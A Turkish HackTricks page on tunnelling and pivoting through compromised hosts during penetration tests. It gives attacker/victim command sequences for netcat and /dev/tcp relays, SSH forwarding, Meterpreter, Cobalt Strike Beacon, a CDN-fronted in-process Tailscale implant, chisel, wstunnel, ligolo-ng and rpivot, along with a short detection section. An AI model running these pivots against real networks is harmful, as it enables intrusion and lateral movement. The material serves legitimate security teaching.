# <span class="translation-source-anchor" id="tunneling-and-port-forwarding"></span>Tünelleme ve Port Yönlendirme

{{#include ../banners/hacktricks-training.md}}

Yerel bir HTTP veya TCP hizmetini herkese açık bir aktarıcı üzerinden yayımlamak için [yerel hizmetleri internete açma](expose-local-to-the-internet.md) bölümüne bakın. Bu bölümde ana makineler arasında yönlendirme ve sıçrama anlatılır.

## <span class="translation-source-anchor" id="nmap-tip"></span>Nmap ipucu

> [!WARNING]
> Nmap'in proxy desteği TCP bağlantılarıyla sınırlıdır ve ping, bağlantı noktası veya işletim sistemi algılama taramalarını etkilemez. Tarayıcı bir SOCKS proxy'sinin arkasındaysa **ana bilgisayar bulmayı devre dışı bırakın** (`-Pn`) ve **TCP connect taraması** (`-sT`) kullanın.<sup>[[5]](#references)</sup>

## **Bash**

**Ana makine -> Sıçrama makinesi -> İçA -> İçB**

Son komut, hesabı ve WinRM ana makinesini belirtmek için Evil-WinRM'nin `-u` ve `-i` seçeneklerini kullanır; varsayılan WinRM bağlantı noktası 5985'tir.<sup>[[4]](#references)</sup>

```bash
# On the jump server connect the port 3333 to the 5985
mknod backpipe p;
nc -lvnp 5985 0<backpipe | nc -lvnp 3333 1>backpipe

# On InternalA accessible from Jump and can access InternalB
## Expose port 3333 and connect it to the winrm port of InternalB
exec 3<>/dev/tcp/internalB/5985
exec 4<>/dev/tcp/Jump/3333
cat <&3 >&4 &
cat <&4 >&3 &

# From the host, you can now access InternalB from the Jump server
evil-winrm -u username -i Jump
```

## **SSH**

OpenSSH, X11 bağlantılarını, rastgele TCP bağlantı noktalarını ve Unix etki alanı yuvalarını şifreli kanalı üzerinden yönlendirebilir.<sup>[[6]](#references)</sup>

SSH grafik bağlantısı (X)

`-Y` güvenilir X11 yönlendirmesini etkinleştirir; `-C` ise yönlendirilen verilerin sıkıştırılmasını ister.<sup>[[6]](#references)</sup>

```bash
ssh -Y -C <user>@<ip> #-Y is less secure but faster than -X
```

### <span class="translation-source-anchor" id="remote-port2port"></span>Uzak Port2Port

SSH Sunucusunda Yeni Bağlantı Noktası Aç --> Diğer bağlantı noktası

Uzak (`-R`) yönlendirme, SSH sunucusunda dinleme yapar ve yerel tarafa bağlanır; açıkça belirtilen bağlama adresi, bu dinleyiciye hangi arayüzlerden erişilebileceğini belirler.<sup>[[6]](#references)</sup>

```bash
ssh -R 0.0.0.0:10521:127.0.0.1:1521 user@10.0.0.1 #Local port 1521 accessible in port 10521 from everywhere
```

```bash
ssh -R 0.0.0.0:10521:10.0.0.1:1521 user@10.0.0.1 #Remote port 1521 accessible in port 10521 from everywhere
```

### Port2Port

Yerel bağlantı noktası --> Ele geçirilmiş ana makine (SSH) --> Üçüncü_makine:BağlantıNoktası

Yerel (`-L`) yönlendirme, istemcide dinleme yapar ve hedefe SSH sunucusu tarafından bağlanır.<sup>[[6]](#references)</sup>

```bash
ssh -i ssh_key <user>@<ip_compromised> -L <attacker_port>:<ip_victim>:<remote_port> [-p <ssh_port>] [-N -f]  #This way the terminal is still in your host
#Example
sudo ssh -L 631:<ip_victim>:631 -N -f -l <username> <ip_compromised>
```

### <span class="translation-source-anchor" id="port2hostnet-proxychains"></span>Bağlantı Noktasından Ana Makine Ağına (proxychains)

Yerel Bağlantı Noktası --> Ele geçirilmiş ana makine (SSH) --> Herhangi bir yer

Dinamik (`-D`) yönlendirme, bağlantıların uzak taraftan açıldığı yerel bir SOCKS4/SOCKS5 dinleyicisi oluşturur.<sup>[[6]](#references)</sup>

```bash
ssh -f -N -D <attacker_port> <username>@<ip_compromised> #All sent to local port will exit through the compromised server (use as proxy)
```

### <span class="translation-source-anchor" id="multi-hop-with-proxyjump"></span>ProxyJump ile çoklu atlama

`-J`/`ProxyJump`, hedefe virgülle ayrılmış bir veya daha fazla sıçrama ana makinesi üzerinden bağlanır. Yönlendirme seçenekleri son SSH bağlantısına aittir; bu nedenle aşağıdaki SOCKS dinleyicisi hedeflere ilk ara sunucudan değil, `internal-target` üzerinden bağlanır. Bu, bir atlama ana makinesinde oturum açıp orada ikinci bir SSH istemcisi başlatma gereğini ortadan kaldırır.<sup>[[6]](#references)</sup>

```bash
# Reach the final SSH server through two bastions
ssh -J user1@jump1:22,user2@jump2:22 user3@internal-target

# Create a local SOCKS proxy whose connections exit from internal-target
ssh -J user1@jump1,user2@jump2 -N -D 127.0.0.1:1080 user3@internal-target
```

Atlama makinelerine özgü seçenekler `~/.ssh/config` dosyasına eklenmelidir; hedef için amaçlanan komut satırı yapılandırması ara ana makinelere otomatik olarak uygulanmaz.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="reverse-port-forwarding"></span>Ters Bağlantı Noktası Yönlendirme

Bu yöntem, iç ağdaki ana makinelerden DMZ üzerinden kendi ana makinenize ters kabuk bağlantıları almak için kullanışlıdır:

Sunucunun `GatewayPorts` ayarı, uzak bir yönlendirmenin loopback arabiriminin dışına bağlanıp bağlanamayacağını belirler; varsayılanı `no` değeridir.<sup>[[7]](#references)</sup>

```bash
ssh -i dmz_key -R <dmz_internal_ip>:443:0.0.0.0:7000 root@10.129.203.111 -vN
# Now you can send a rev to dmz_internal_ip:443 and capture it in localhost:7000
# Note that port 443 must be open
# Also, remmeber to edit the /etc/ssh/sshd_config file on Ubuntu systems
# and change the line "GatewayPorts no" to "GatewayPorts yes"
# to be able to make ssh listen in non internal interfaces in the victim (443 in this case)
```

### <span class="translation-source-anchor" id="vpn-tunnel"></span>VPN Tüneli

Kök kullanıcıya dayalı bu örnek, her iki ana makinede de tünel aygıtları oluşturur. Sunucunun tun yönlendirmesine izin vermesi ve seçilen hesabın tun aygıtına erişebilmesi gerekir; burada `root` hesabını kullanmanın bir yolu `PermitRootLogin yes` ayarını yapmaktır.<sup>[[6]](#references)[[7]](#references)</sup>\
`PermitRootLogin yes`\
`PermitTunnel yes`

```bash
ssh root@server -w any:any #This will create Tun interfaces in both devices
ip addr add 1.1.1.2/32 peer 1.1.1.1 dev tun0 #Client side VPN IP
ip link set tun0 up #Activate the client side network interface
ip addr add 1.1.1.1/32 peer 1.1.1.2 dev tun0 #Server side VPN IP
ip link set tun0 up #Activate the server side network interface
```

Sunucu tarafında yönlendirmeyi etkinleştirin

```bash
echo 1 > /proc/sys/net/ipv4/ip_forward
iptables -t nat -A POSTROUTING -s 1.1.1.2 -o eth0 -j MASQUERADE
```

İstemci tarafında yeni bir rota ayarlayın

```
route add -net 10.0.0.0/16 gw 1.1.1.1
```

> [!NOTE]
> **Güvenlik – Terrapin Saldırısı (CVE-2023-48795)**  
> OpenSSH 9.6, Terrapin'in taşıma katmanının başındaki bütünlük saldırısına karşı koymak için strict-KEX uzantısını ekledi. Mümkün olduğunda her iki eşte de güncelleme yapın ve eski uygulamalar için yalnızca sürüme bakarak yönlendirilen bir kanalın korunduğunu varsaymak yerine üretici yönergelerini izleyin.<sup>[[8]](#references)</sup>

## SSHUTTLE

Bir ana makine üzerinden bir **alt ağa** giden tüm **trafiği** **ssh** aracılığıyla **tünelleyebilirsiniz** .\
Örneğin, 10.10.10.0/24 adresine giden tüm trafiği yönlendirmek için

`sshuttle`, SSH üzerinden şeffaf vekil sunucu işlevi sağlar ve aşağıda gösterildiği gibi alt ağların seçilmesini ve özel bir SSH komutunun kullanılmasını destekler.<sup>[[9]](#references)</sup>

```bash
pip install sshuttle
sshuttle -r user@host 10.10.10.10/24
```

Özel anahtarla bağlanın

```bash
sshuttle -D -r user@host 10.10.10.10 0/0 --ssh-cmd 'ssh -i ./id_rsa'
# -D : Daemon mode
```

## Meterpreter

Metasploit'in `portfwd` modülü yerel ve uzak yönlendirmeyi desteklerken SOCKS vekil sunucu modülü, oturum rotalarıyla veya `autoroute` ile çalışacak şekilde tasarlanmıştır ve bu örneklerde varsayılan olarak 1080 numaralı bağlantı noktasını dinler.<sup>[[10]](#references)[[11]](#references)[[12]](#references)</sup>

### Port2Port

Yerel bağlantı noktası --> Ele geçirilmiş ana makine (etkin oturum) --> Third_box:Port

```bash
# Inside a meterpreter session
portfwd add -l <attacker_port> -p <Remote_port> -r <Remote_host>
```

### SOCKS

```bash
background# meterpreter session
route add <IP_victim> <Netmask> <Session> # (ex: route add 10.10.10.14 255.255.255.0 8)
use auxiliary/server/socks_proxy
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

Başka bir yol:

```bash
background #meterpreter session
use post/multi/manage/autoroute
set SESSION <session_n>
set SUBNET <New_net_ip> #Ex: set SUBNET 10.1.13.0
set NETMASK <Netmask>
run
use auxiliary/server/socks_proxy
set VERSION 4a
run #Proxy port 1080 by default
echo "socks4 127.0.0.1 1080" > /etc/proxychains.conf #Proxychains
```

## Cobalt Strike

Cobalt Strike'ın Beacon'ı, SOCKS4a/SOCKS5 bağlantılarını bir Beacon üzerinden aktarabilir; `rportfwd` ele geçirilmiş ana makinede bağlantı noktası bağlarken, `rportfwd_local` hedef bağlantısını Cobalt Strike istemcisinden başlatır.<sup>[[13]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="socks-proxy"></span>SOCKS proxy’si

Beacon üzerinden trafiği yönlendirmesi gereken arayüzlerde Team Server üzerinde bir bağlantı noktası açın.<sup>[[13]](#references)</sup>

```bash
beacon> socks 1080
[+] started SOCKS4a server on: 1080

# Set port 1080 as proxy server in proxychains.conf
proxychains nmap -n -Pn -sT -p445,3389,5985 10.10.17.25
```

### rPort2Port

> [!WARNING]
> Bu durumda **bağlantı noktası Team Server’da değil, Beacon ana bilgisayarında açılır** ve trafik Team Server’a, oradan da belirtilen ana bilgisayar:bağlantı noktasına gönderilir.<sup>[[14]](#references)</sup>

```bash
rportfwd [bind port] [forward host] [forward port]
rportfwd stop [bind port]
```

Ters yönlü bağlantı noktası yönlendirme kılavuzu şu davranışı belirtir:<sup>[[14]](#references)</sup>

- Beacon’ın ters bağlantı noktası yönlendirmesi, **tek tek makineler arasında aktarma yapmak için değil, trafiği Team Server’a tünellemek için** tasarlanmıştır.
- Trafik, P2P bağlantıları da dâhil olmak üzere **Beacon’ın C2 trafiği içinde tünellenir**.
- Yüksek numaralı bağlantı noktaları genellikle ayrıcalıklı bağlantı noktası kısıtlamalarını önler; ancak hedef işletim sisteminin ilkeleri ve mevcut dinleyiciler yine de geçerlidir.

### <span class="translation-source-anchor" id="rport2port-local"></span>Yerel rPort2Port

> [!WARNING]
> Bu durumda **bağlantı noktası Team Server’da değil, Beacon ana bilgisayarında açılır** ve **trafik Cobalt Strike istemcisine gönderilir** (Team Server’a değil), oradan da belirtilen ana bilgisayar:bağlantı noktasına iletilir.<sup>[[14]](#references)</sup>

```bash
rportfwd_local [bind port] [forward host] [forward port]
rportfwd_local stop [bind port]
```

## <span class="translation-source-anchor" id="yggdrasil-userspace-overlay-with-yggstack"></span>yggstack ile Yggdrasil kullanıcı alanı yer paylaşım ağı

[Yggstack](https://github.com/yggdrasil-network/yggstack), TUN arayüzü veya yönetici ayrıcalıkları olmadan Yggdrasil’in şifreli IPv6 ağına katılır. Yer paylaşım ağına bağlantılar için yerel bir SOCKS5 dinleyicisi ve her iki yönde TCP iletimi sağlar.<sup>[[64]](#references)</sup> Bir pivotun yapılandırılmış bir eşe erişebilmesi gerekir, operatör uç noktasının da yer paylaşım ağı adresine erişmek için ağa katılması gerekir.<sup>[[65]](#references)</sup>

Bir yapılandırma oluşturun ve `Peers` bölümüne erişilebilir bir eş URI’si ekleyin, ardından SOCKS dinleyicisi veya uzak bağlantı noktası açığa çıkarma modunu seçin.<sup>[[64]](#references)[[65]](#references)</sup> İkinci mod, `127.0.0.1:8080` adresine bağlanmış bir hizmeti, sıradan İnternet’te değil, düğümün Yggdrasil adresindeki `18080` bağlantı noktasında erişime açar. Herkese açık bir yer paylaşım ağında diğer düğümler açığa çıkarılan hizmete erişebilir; bu nedenle eş bağlantısı bir erişim denetimi sınırı oluşturmaz.<sup>[[64]](#references)[[66]](#references)</sup> Aşağıdaki komutlar aynı düğümü çalıştırmanın alternatif yollarıdır.<sup>[[64]](#references)</sup>

```bash
./yggstack -genconf > yggdrasil.conf
# Add a peer URI to the Peers section of yggdrasil.conf first.
./yggstack -useconffile yggdrasil.conf -socks 127.0.0.1:1080
./yggstack -useconffile yggdrasil.conf -remote-tcp 18080:127.0.0.1:8080
```

Bir Go aracısı, ayrı bir `yggstack` işlemi başlatmak yerine kullanıcı alanı yığınını içine gömebilir. ESET, her başlangıçta yeni bir Ed25519 kimliği oluşturarak yer paylaşım ağındaki IPv6 adresini değiştiren ve açıklanan düğüm meta verilerini sınırlamak için `NodeInfo` değerini boş, `NodeInfoPrivacy` değerini ise etkin olarak ayarlayan bir uygulamayı belgeledi. Yer paylaşım ağı içindeki bir HTTPS uç noktasıyla iletişim kurabiliyor ve yerel bir TCP dinleyicisini yer paylaşım ağı adresi üzerinden erişime açabiliyordu.<sup>[[64]](#references)[[67]](#references)</sup>

Yer paylaşım ağı, sıradan bir dışarı yönlü trafik görünümünde nihai hedefi gizleyebilir; ancak eş bağlantılarını veya doğrudan eşlerin görebildiği kaynak IP adresini gizleyemez. Yggdrasil anonimlik sağlamaz.<sup>[[66]](#references)[[67]](#references)</sup> Şifreli aktarım ile anonimlik arasındaki fark için [ağ gizliliği ve anonim bağlantı](../privacy/network-privacy-and-anonymous-connectivity.md) bölümüne bakın.

## <span class="translation-source-anchor" id="tailcat-accountless-userspace-tcp-forwarding"></span>Tailcat: hesapsız kullanıcı alanı TCP iletimi

Tailcat, Tailscale’in kontrol düzlemi olmadan WireGuard/NAT geçişi/DERP veri düzlemini kullanır. Ne bir Tailscale hesabı ne de yönetici ayrıcalıkları gerektirir; ayrıca ana makine rotaları yüklemez veya DNS'i değiştirmez. [Tailscale Serve/Funnel](expose-local-to-the-internet.md#tailscale-funnel--serve) ya da süreç içi [BOFScale tailnet](#bofscale---cdn-fronted-in-process-tailnet)'in aksine, sunucu bir *tailcat adresini* bant dışı paylaşır. İstemci, uzak düğümde sunulan bir porta erişmek için bu adresi kullanır.<sup>[[62]](#references)</sup>

Uzak düğümde `4444` numaralı portta zaten dinleyen bir TCP hizmeti için orada `serve`'ü başlatın ve yazdırılan adresi istemcideki `forward`'a iletin. İkinci komut varsayılan olarak `127.0.0.1:18080` adresine bağlanır; böylece yalnızca normal TCP soketlerini destekleyen yerel bir süreç bu geri döngü portuna bağlanabilirken Tailcat trafiğini uzak `4444` numaralı porta taşır.<sup>[[62]](#references)</sup> Port numaraları Tailcat'e özgü değildir.<sup>[[62]](#references)</sup>

```bash
# Remote node with a service on localhost:4444
tailcat serve 4444
# Client node; replace the placeholder with the address printed above
tailcat forward <tc-address> 18080:4444
```

Adres, sunucunun WireGuard genel anahtarını ve mevcut sürümlerde varsayılan olarak önceden paylaşılan bir anahtarı içerir. Bu adresi bir kimlik bilgisi gibi değerlendirin: kısıtlamasız bir sunucu, adresi bilen bir eşin bağlantısını kabul eder. Geçici bir adres, sunucu kapatıldığında çalışmayı durdurur. Kaydedilmiş bir `default` anahtarı, yalın `serve` komutunun sonraki çalıştırmalarda kararlı bir adresi yeniden kullanmasını sağlar; bu nedenle başlangıç iletisini kontrol edin ve adres açığa çıkabilecekse istemcileri `serve --allow` ile kısıtlayın.<sup>[[62]](#references)</sup>

Bağlantılar doğrudan bir UDP yolu veya DERP aktarıcısı kullanabilir. Bu, özel bir C2 etki alanı gereksinimini ortadan kaldırır, ancak ağ etkinliğini görünmez kılmaz.<sup>[[62]](#references)[[63]](#references)</sup>

## <span class="translation-source-anchor" id="bofscale---cdn-fronted-in-process-tailnet"></span>BOFScale - CDN üzerinden yönlendirilen süreç içi tailnet

[BOFScale](https://github.com/NetSPI/BOFscale), TUN sürücüsü veya hizmeti yüklemeden değiştirilmiş bir Tailscale yer paylaşım ağını Windows C2 implantının içinde çalıştırır. Üç bileşeni şunlardır: eşzamansız bir CGo `c-shared` `tailscaled` BOF-PE, yerel API ile iletişim kuran küçük bir C++ BOF-PE ve eşzamansız bir `socksportfwd` TCP-SOCKS5 köprüsü.<sup>[[53]](#references)[[54]](#references)</sup>

### <span class="translation-source-anchor" id="cdn-compatible-ts2021-and-derp"></span>CDN uyumlu TS2021 ve DERP

Tailscale, Noise tabanlı TS2021 kontrol kanalı ve DERP aktarımı için normalde özel HTTP yükseltmeleri kullanır. BOFScale bu bayt akışlarını korur, ancak bunları RFC 6455 WebSocket'leri içinde `Sec-WebSocket-Protocol: ts2021` veya `derp` kullanarak taşır; böylece operatör denetimindeki bir Headscale/DERP kaynağı, yalnızca standart WebSocket yükseltmelerini kabul eden bir CDN'in arkasında bulunabilir. Yamalı istemci, HTTP `500` sonrasında TS2021'i WebSocket üzerinden yeniden dener, HTTP `426` sonrasında DERP'i yeniden dener ve DERP WebSocket arayıcısının ana makine proxy yapılandırmasına uymasını sağlar; BOF, başarısız olduğu bilinen ilk denemeyi atlamak için `TS_DEBUG_DERP_WS_CLIENT=1` ayarını yapar.<sup>[[53]](#references)[[54]](#references)</sup>

CDN ve kaynak proxy'si `/ts2021` ile `/derp` için WebSocket yükseltmelerini korumalı, `/key` isteklerini normal HTTP olarak iletmeli ve aktarıcı oturumları süresiz açık kalabileceğinden dahili okuma/yazma zaman aşımlarını devre dışı bırakmalıdır. Sağlanan Headscale yapılandırması `verify_clients` ayarını etkinleştirir, yalnızca operatörün gömülü DERP eşlem dosyasını yayımlar ve Tailscale tarafından işletilen aktarıcılara geri dönüşü önlemek için `derp.urls` listesini boş bırakır.<sup>[[53]](#references)[[54]](#references)</sup>

### <span class="translation-source-anchor" id="in-process-daemon-and-named-pipe-control"></span>Süreç içi arka plan programı ve adlandırılmış kanal üzerinden denetim

Üzerine yazılmadığı sürece BOF giriş noktası, `tailscaled`'i `-tun=userspace-networking`, `-state mem:` ve `-no-logs-no-support` seçenekleriyle başlatır, ardından UUID ile adlandırılmış bir kanal oluşturur. Go stdout/stderr akışlarını bir işletim sistemi kanalı üzerinden Beacon çıktı API'sine yönlendirir; böylece arka plan programı ve Go çalışma zamanı bütünüyle bellekte kalır, ancak durum ve günlükler bir Tailscale dizinine yazılmaz.<sup>[[53]](#references)[[54]](#references)</sup>

Hafif istemci, bu kanal üzerinden Tailscale'in HTTP/1.0 yerel API'sini yeniden oluşturur. Ardışı `SECURITY_SQOS_PRESENT | SECURITY_IMPERSONATION` ile açar; çünkü arka plan hizmetinin `safesocket` katmanı ardışık düzen istemcisinin kimliğine bürünür, `Tailscale-Cap: 125` gönderir ve yerel API'yi `up`, `down`, `status`, rota duyurusu ve kapatma işlemlerine eşler.<sup>[[53]](#references)[[54]](#references)</sup>

> [!WARNING]
> Arka plan hizmetinden kapatmasını istedikten sonra elle eşlenmiş bir Go BOF-PE'yi kaldırmayın: çalışma zamanı ve çöp toplayıcı goroutineleri, yükleyicinin eşlemesini kaldırdığı bellekten çalışmayı sürdürebilir. Son temizlik için `tailscaled`'i tek kullanımlık bir süreçte çalıştırın ve bu süreci sonlandırın.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="bridge-host-originated-traffic-through-userspace-socks5"></span>Kullanıcı alanı SOCKS5 ile ana bilgisayardan kaynaklanan trafiği köprüleme

Gelen tailnet bağlantıları ve duyurulan alt ağ rotaları kullanıcı alanı ağ yığını içinde çalışır; ancak ele geçirilmiş ana bilgisayardaki normal süreçlerin örtüşen ağa giden bir işletim sistemi rotası yoktur. Bu nedenle `socksportfwd`, kurban tarafına bakan bir TCP bağlantı noktasını dinler, arka plan hizmetinin `0.0.0.0:1080` dinleyicisiyle SOCKS5 `NO AUTH` anlaşmasını yapar, bir tailnet hedefine yönelik `CONNECT` isteği gönderir ve her iki yöndeki trafiği eşzamansız olarak aktarır. Hedef bir MagicDNS adı olduğunda `ATYP_DOMAIN` kullanır; böylece adı Windows çözümleyicisine açığa çıkarmadan `tailscaled` çözümler.<sup>[[53]](#references)[[54]](#references)</sup>

Aşağıda temel bir operatör akışı gösterilmiştir; CDN tasarımında stok Tailscale kullanılamayacağından hem operatör düğümü hem de implant yamalı ikili dosyaları kullanmalıdır.<sup>[[53]](#references)[[54]](#references)</sup>

```bash
HEADSCALE_HOSTNAME=<cdn-hostname> docker compose up
# Start tailscaled as an asynchronous BOF and copy its printed pipe name
tailscaled
tailscale --socket '\\.\pipe\<uuid>' up --auth-key <key> --login-server https://<cdn-hostname>
tailscale --socket '\\.\pipe\<uuid>' set --advertise-routes <victim-cidr>
socksportfwd --t <operator-magicdns-name> --tp 8888 --p 8888
```

Yerel yönlendirme, görünürdeki kimlik doğrulama dinleyicisini aktarım aracından ayırabilir: bir makineyi ele geçirilmiş ana bilgisayarın bağlı bağlantı noktasında kimlik doğrulamaya zorlayın, bu trafiği tailnet üzerinden `ntlmrelayx`'e yönlendirin ve ardından AD CS, LDAP, HTTP, SMB veya uyumlu başka bir hedefe aktarın. Güvenlik açığına özgü aşamalar için [WebDAV NTLM zorlama](../windows-hardening/ntlm/places-to-steal-ntlm-creds.md#webdav-auth-coercion--credential-validation-via-davclntdlldavsetcookie) ve [AD CS'ye ESC8 aktarması](../windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.md#ntlm-relay-to-ad-cs-http-endpoints--esc8) sayfalarına bakın; BOFScale yalnızca aktarım aracıdır.<sup>[[54]](#references)</sup>

### <span class="translation-source-anchor" id="detection"></span>Tespit

Tek bir zayıf gösterge yerine göstergelerin birleşimini araştırın: normalde Go tabanlı olmayan bir süreçte Go çalışma zamanı, izinleri geniş SDDL'ye sahip bir UUID ardışık düzeni `D:(A;;GA;;;WD)`, beklenmeyen bir `0.0.0.0:1080` SOCKS dinleyicisi ve CDN adreslerine uzun süreli TLS WebSocket bağlantıları. TLS incelemesi yapılıyorsa, sahibi yetkili bir `tailscaled` hizmeti olmayan süreçlerde `Sec-WebSocket-Protocol: derp` veya `ts2021` değerlerini işaretleyin. Depodaki `bofscale.yar` kuralları, üç BOF-PE bileşeninin tümü için bellek imzaları sağlar.<sup>[[53]](#references)[[54]](#references)</sup>

## reGeorg

[https://github.com/sensepost/reGeorg](https://github.com/sensepost/reGeorg)

Proje, `tunnel.aspx`, `tunnel.ashx`, `tunnel.jsp` ve `tunnel.php` gibi web tüneli uç noktaları sağlar; yerel proxy'yi başlatmadan önce desteklenen uç noktalardan birini yükleyin.<sup>[[15]](#references)</sup>

```bash
python reGeorgSocksProxy.py -p 8080 -u http://upload.sensepost.net:8080/tunnel/tunnel.jsp
```

## Chisel

Bunu [https://github.com/jpillora/chisel](https://github.com/jpillora/chisel)\
Chisel'in sürümler sayfasından indirebilirsiniz. Chisel, SSH korumalı bir bağlantı kullanarak TCP/UDP trafiğini HTTP üzerinden taşır; uyumlu istemci/sunucu derlemelerini kullanın ve seçtiğiniz sürümün komut söz dizimini doğrulayın.<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="socks-1"></span>soketler

```bash
./chisel server -p 8080 --reverse #Server -- Attacker
./chisel-x64.exe client 10.10.14.3:8080 R:socks #Client -- Victim
#And now you can use proxychains with port 1080 (default)

./chisel server -v -p 8080 --socks5 #Server -- Victim (needs to have port 8080 exposed)
./chisel client -v 10.10.10.10:8080 socks #Attacker
```

### <span class="translation-source-anchor" id="port-forwarding"></span>Bağlantı noktası yönlendirme

```bash
./chisel_1.7.6_linux_amd64 server -p 12312 --reverse #Server -- Attacker
./chisel_1.7.6_linux_amd64 client 10.10.14.20:12312 R:4505:127.0.0.1:4505 #Client -- Victim
```

## wstunnel

[`wstunnel`](https://github.com/erebe/wstunnel), statik veya dinamik yönlendirmeleri WebSocket, HTTP/2 ya da WebTransport (QUIC üzerinden HTTP/3) üzerinden taşır. Güncel derlemeler TCP, UDP, Unix soketleri, stdio, SOCKS5, HTTP proxy kullanımı ve Linux şeffaf proxy dinleyicilerini hem ileri hem de ters modlarda destekler.<sup>[[52]](#references)</sup>

### <span class="translation-source-anchor" id="reverse-socks5-pivot"></span>Ters SOCKS5 pivotu

Sunucuyu saldırgan makinede çalıştırın ve `-R` ile pivotun dışarı doğru bağlantı kurmasını sağlayın. Bu yönde SOCKS5 dinleyicisi **sunucuda** oluşturulur; istenen bağlantılar ise **istemci/pivot** ağından başlatılır.<sup>[[52]](#references)</sup>

```bash
# Attacker: use a certificate valid for pivot.example
wstunnel server --tls-certificate cert.pem --tls-private-key key.pem wss://0.0.0.0:443

# Pivot: expose an attacker-side, loopback-only SOCKS5 listener
wstunnel client --tls-verify-certificate \
  -R 'socks5://127.0.0.1:1080' wss://pivot.example:443

# Attacker
proxychains nmap -n -Pn -sT -p 445,3389 10.10.10.0/24
```

Ters statik yönlendirme de aynı yönü kullanır. Örneğin aşağıdaki komut, pivotun erişebildiği `10.10.10.20:445` adresini saldırganın loopback'indeki `8445` bağlantı noktasında kullanıma açar:<sup>[[52]](#references)</sup>

```bash
wstunnel client --tls-verify-certificate \
  -R 'tcp://127.0.0.1:8445:10.10.10.20:445' wss://pivot.example:443
```

### <span class="translation-source-anchor" id="egress-and-transport-details"></span>Dış bağlantı ve aktarım ayrıntıları

- Açık bir HTTP proxy'sinden geçmek için istemciye `-p http://user:pass@proxy:8080` ekleyin. İç ağ adlarının yerel çözümleyiciye sızmak yerine tünelin ötesinde çözümlenmesi için `socks5h://127.0.0.1:1080` adresini `curl` gibi istemcilerde kullanın (veya uygulamada proxy üzerinden DNS çözümlemesini etkinleştirin).<sup>[[52]](#references)</sup>
- `wss://`, TLS korumalı WebSocket'i seçer. `https://` istemcisi HTTP/2'yi seçer; ancak ters proxy/CDN'lerin arabelleğe alması veya HTTP/1'e dönüştürmesi çift yönlü akışı genellikle bozar. Bu modu test ederken wstunnel sunucusunu doğrudan kullanıma açın.<sup>[[52]](#references)</sup>
- `wts://`, QUIC üzerinden WebTransport'u seçer. Sunucuyu `--enable-webtransport` seçeneğiyle (veya `wts://` dinleme URL'siyle) başlatın ve dinleme bağlantı noktasında UDP'ye izin verin. Bu mod, geleneksel bir HTTP `CONNECT` proxy'sinden geçemez; çünkü bu proxy TCP taşır.<sup>[[52]](#references)</sup>

> [!WARNING]
> Üst proje, kendi içinde bulunan kendinden imzalı sertifikanın gizlilik koruması olarak değerlendirilmemesi gerektiği konusunda uyarıyor. Geçerli bir özel sertifika ile `--tls-verify-certificate` seçeneğini (veya mTLS'yi) tercih edin; uzaktan erişim bilerek kullanılmıyorsa proxy dinleyicilerini loopback üzerinde tutun ve gizliliğin önemli olduğu durumlarda hâlihazırda güvenli olan protokolleri tünelleyin.<sup>[[52]](#references)</sup>

## Ligolo-ng

[https://github.com/nicocha30/ligolo-ng](https://github.com/nicocha30/ligolo-ng)

Ligolo-ng hızlı başlangıç kılavuzu, proxy üzerinde bir TUN arayüzünü, aracı için sertifika parmak izi doğrulamasını ve tünellenen ağ için rota yapılandırmasını açıklar.<sup>[[17]](#references)</sup>

### <span class="translation-source-anchor" id="tunneling"></span>Tünelleme

```bash
# Start proxy server and automatically generate self-signed TLS certificates -- Attacker
sudo ./proxy -selfcert
# Create an interface named "ligolo" -- Attacker
interface_create --name "ligolo"
# Print the currently used certificate fingerprint -- Attacker
certificate_fingerprint
# Start the agent with certification validation -- Victim
./agent -connect <ip_proxy>:11601 -v -accept-fingerprint <fingerprint>
# Select the agent -- Attacker
session
1
# Start the tunnel on the proxy server -- Attacker
tunnel_start --tun "ligolo"
# Display the agent's network configuration -- Attacker
ifconfig
# Create a route to the agent's specified network -- Attacker
interface_add_route --name "ligolo" --route <network_address_agent>/<netmask_agent>
# Display the tun interfaces -- Attacker
interface_list
```

### <span class="translation-source-anchor" id="agent-binding-and-listening"></span>Aracıyı Bağlama ve Dinleme

Ligolo-ng, proxy tarafındaki bir adrese yönlendirme yapmak üzere aracı üzerinde dinleyiciler ekleyebilir. Ayrıca, aracıdaki yerel hizmetlere erişmek için ayrılmış `240.0.0.0/4` aralığına rota eklenebilir.<sup>[[18]](#references)[[19]](#references)</sup>

```bash
# Establish a tunnel from the proxy server to the agent
# Create a TCP listening socket on the agent (0.0.0.0) on port 30000 and forward incoming TCP connections to the proxy (127.0.0.1) on port 10000 -- Attacker
listener_add --addr 0.0.0.0:30000 --to 127.0.0.1:10000 --tcp
# Display the currently running listeners on the agent -- Attacker
listener_list
```

### <span class="translation-source-anchor" id="access-agents-local-ports"></span>Aracının Yerel Bağlantı Noktalarına Erişin

```bash
# Establish a tunnel from the proxy server to the agent
# Create a route to redirect traffic for 240.0.0.1 to the Ligolo-ng interface to access the agent's local services -- Attacker
interface_add_route --name "ligolo" --route 240.0.0.1/32
```

## Rpivot

[https://github.com/klsecservices/rpivot](https://github.com/klsecservices/rpivot)

Rpivot, ters tüneli kurban makineden başlatır ve saldırganın loopback adresinde bir SOCKS4 proxy'si kullanıma açar. README dosyasında NTLM proxy kimlik bilgileri ve karma seçenekleri de açıklanır.<sup>[[20]](#references)</sup>

```bash
attacker> python server.py --server-port 9999 --server-ip 0.0.0.0 --proxy-ip 127.0.0.1 --proxy-port 1080
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999
```

**NTLM proxy'si** üzerinden pivot yapın

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --password P@ssw0rd
```

```bash
victim> python client.py --server-ip <rpivot_server_ip> --server-port 9999 --ntlm-proxy-ip <proxy_ip> --ntlm-proxy-port 8080 --domain CONTOSO.COM --username Alice --hashes 9b9850751be2515c8231e5189015bbe6:49ef7638d69a01f26d96ed673bf50c45
```

## **Socat**

[https://github.com/andrew-d/static-binaries](https://github.com/andrew-d/static-binaries)

